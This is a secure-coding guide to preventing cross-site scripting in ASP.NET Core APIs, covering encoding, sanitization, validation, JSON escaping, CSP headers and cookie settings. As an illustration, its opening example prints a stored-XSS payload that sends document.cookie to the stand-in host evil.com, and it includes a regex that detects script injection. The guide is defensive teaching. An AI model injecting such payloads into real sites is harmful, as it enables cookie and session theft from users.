# XSS (Cross-Site Scripting) Prevention

## What Is XSS?

XSS occurs when an attacker injects **malicious JavaScript** into your application that executes in other users' browsers. It can steal cookies, session tokens, or perform actions as the victim.

```
Attacker submits:    <script>document.location='https://evil.com?c='+document.cookie</script>
Stored in DB:        Product name = "<script>..."
Rendered on page:    Browser executes the script → cookies sent to attacker
```

---

## Types of XSS

| Type        | How It Works                                            | Example                              |
|------------|--------------------------------------------------------|--------------------------------------|
| Stored      | Malicious script saved in database, served to users    | Comment with `<script>` tag          |
| Reflected   | Script in URL parameter, reflected back in response    | Search: `?q=<script>alert(1)</script>` |
| DOM-based   | Client-side JS manipulates DOM with untrusted data     | `innerHTML = userInput`              |

---

## API Backend Protections

### 1. HTML Encode Output

ASP.NET Core MVC/Razor automatically HTML-encodes output. For APIs returning HTML content:

```csharp
using System.Text.Encodings.Web;

public class ProductService
{
    private readonly HtmlEncoder _htmlEncoder;

    public ProductService(HtmlEncoder htmlEncoder)
        => _htmlEncoder = htmlEncoder;

    public ProductDto GetSafeProduct(Product product)
    {
        return new ProductDto(
            product.Id,
            _htmlEncoder.Encode(product.Name),           // Encodes HTML
            _htmlEncoder.Encode(product.Description),    // Encodes HTML
            product.Price);
    }
}

// Input:  <script>alert('xss')</script>
// Output: &lt;script&gt;alert(&#x27;xss&#x27;)&lt;/script&gt;
```

### 2. Sanitize Input on Write

```csharp
using Ganss.Xss;

public class ContentService
{
    private readonly HtmlSanitizer _sanitizer;

    public ContentService()
    {
        _sanitizer = new HtmlSanitizer();
        _sanitizer.AllowedTags.Clear();
        _sanitizer.AllowedTags.UnionWith(["b", "i", "p", "br", "ul", "ol", "li", "a"]);
        _sanitizer.AllowedAttributes.Clear();
        _sanitizer.AllowedAttributes.Add("href");
    }

    public async Task CreateCommentAsync(CreateCommentRequest request)
    {
        var comment = new Comment
        {
            Content = _sanitizer.Sanitize(request.Content),  // Strip dangerous HTML
            UserId = request.UserId
        };

        // <script>alert(1)</script><b>Hello</b>
        // → <b>Hello</b>
    }
}
```

### 3. Validate Input (Reject Dangerous Content)

```csharp
public class CreateProductRequestValidator : AbstractValidator<CreateProductRequest>
{
    public CreateProductRequestValidator()
    {
        RuleFor(x => x.Name)
            .NotEmpty()
            .MaximumLength(200)
            .Must(NotContainHtml).WithMessage("HTML is not allowed in product name");

        RuleFor(x => x.Description)
            .MaximumLength(2000)
            .Must(NotContainScripts).WithMessage("Script tags are not allowed");
    }

    private bool NotContainHtml(string? input)
    {
        if (string.IsNullOrEmpty(input)) return true;
        return !Regex.IsMatch(input, "<[^>]+>");
    }

    private bool NotContainScripts(string? input)
    {
        if (string.IsNullOrEmpty(input)) return true;
        return !Regex.IsMatch(input, @"<script|javascript:|on\w+=",
            RegexOptions.IgnoreCase);
    }
}
```

---

## JSON Serialization (Built-In Protection)

ASP.NET Core's `System.Text.Json` escapes HTML characters in JSON by default:

```csharp
// Input:  <script>alert('xss')</script>
// JSON:   "\u003Cscript\u003Ealert(\u0027xss\u0027)\u003C/script\u003E"

// To customize (be careful):
builder.Services.AddControllers()
    .AddJsonOptions(options =>
    {
        // Default: escapes HTML (safe)
        options.JsonSerializerOptions.Encoder = JavaScriptEncoder.Default;

        // ❌ DANGEROUS — disables HTML escaping
        // options.JsonSerializerOptions.Encoder = JavaScriptEncoder.UnsafeRelaxedJsonEscaping;
    });
```

---

## Security Headers

### Content Security Policy (CSP)

Tells the browser which sources of content are allowed:

```csharp
app.Use(async (context, next) =>
{
    context.Response.Headers.Append(
        "Content-Security-Policy",
        "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'");
    await next();
});
```

### X-Content-Type-Options

Prevents MIME type sniffing:

```csharp
context.Response.Headers.Append("X-Content-Type-Options", "nosniff");
```

### X-XSS-Protection

Legacy browser XSS filter:

```csharp
context.Response.Headers.Append("X-XSS-Protection", "1; mode=block");
```

---

## Cookie Protection

```csharp
// Prevent JavaScript from reading auth cookies
options.Cookie.HttpOnly = true;       // Not accessible via document.cookie
options.Cookie.SecurePolicy = CookieSecurePolicy.Always;  // HTTPS only
options.Cookie.SameSite = SameSiteMode.Strict;  // Prevent CSRF
```

---

## API Best Practices for XSS

```
For API backends (returning JSON, not HTML):

1. Validate input          — reject or flag suspicious content
2. Sanitize stored data    — strip dangerous HTML before saving
3. Set Content-Type        — always return application/json
4. Use HttpOnly cookies    — prevent JS from stealing tokens
5. Set CSP headers         — restrict what scripts can run
6. System.Text.Json        — auto-escapes HTML in JSON (default)
7. Don't return raw HTML   — APIs should return structured data
```

---

## Summary

| Protection                    | What It Does                                |
|------------------------------|---------------------------------------------|
| Input validation              | Reject/flag content with HTML/scripts      |
| HTML sanitization             | Strip dangerous tags, keep safe ones       |
| HTML encoding                 | Convert `<` → `&lt;` for display          |
| Content-Security-Policy       | Browser restricts allowed content sources  |
| HttpOnly cookies              | JS can't read session cookies              |
| System.Text.Json escaping     | Auto-escapes HTML in JSON output           |
| X-Content-Type-Options        | Prevents MIME sniffing                     |
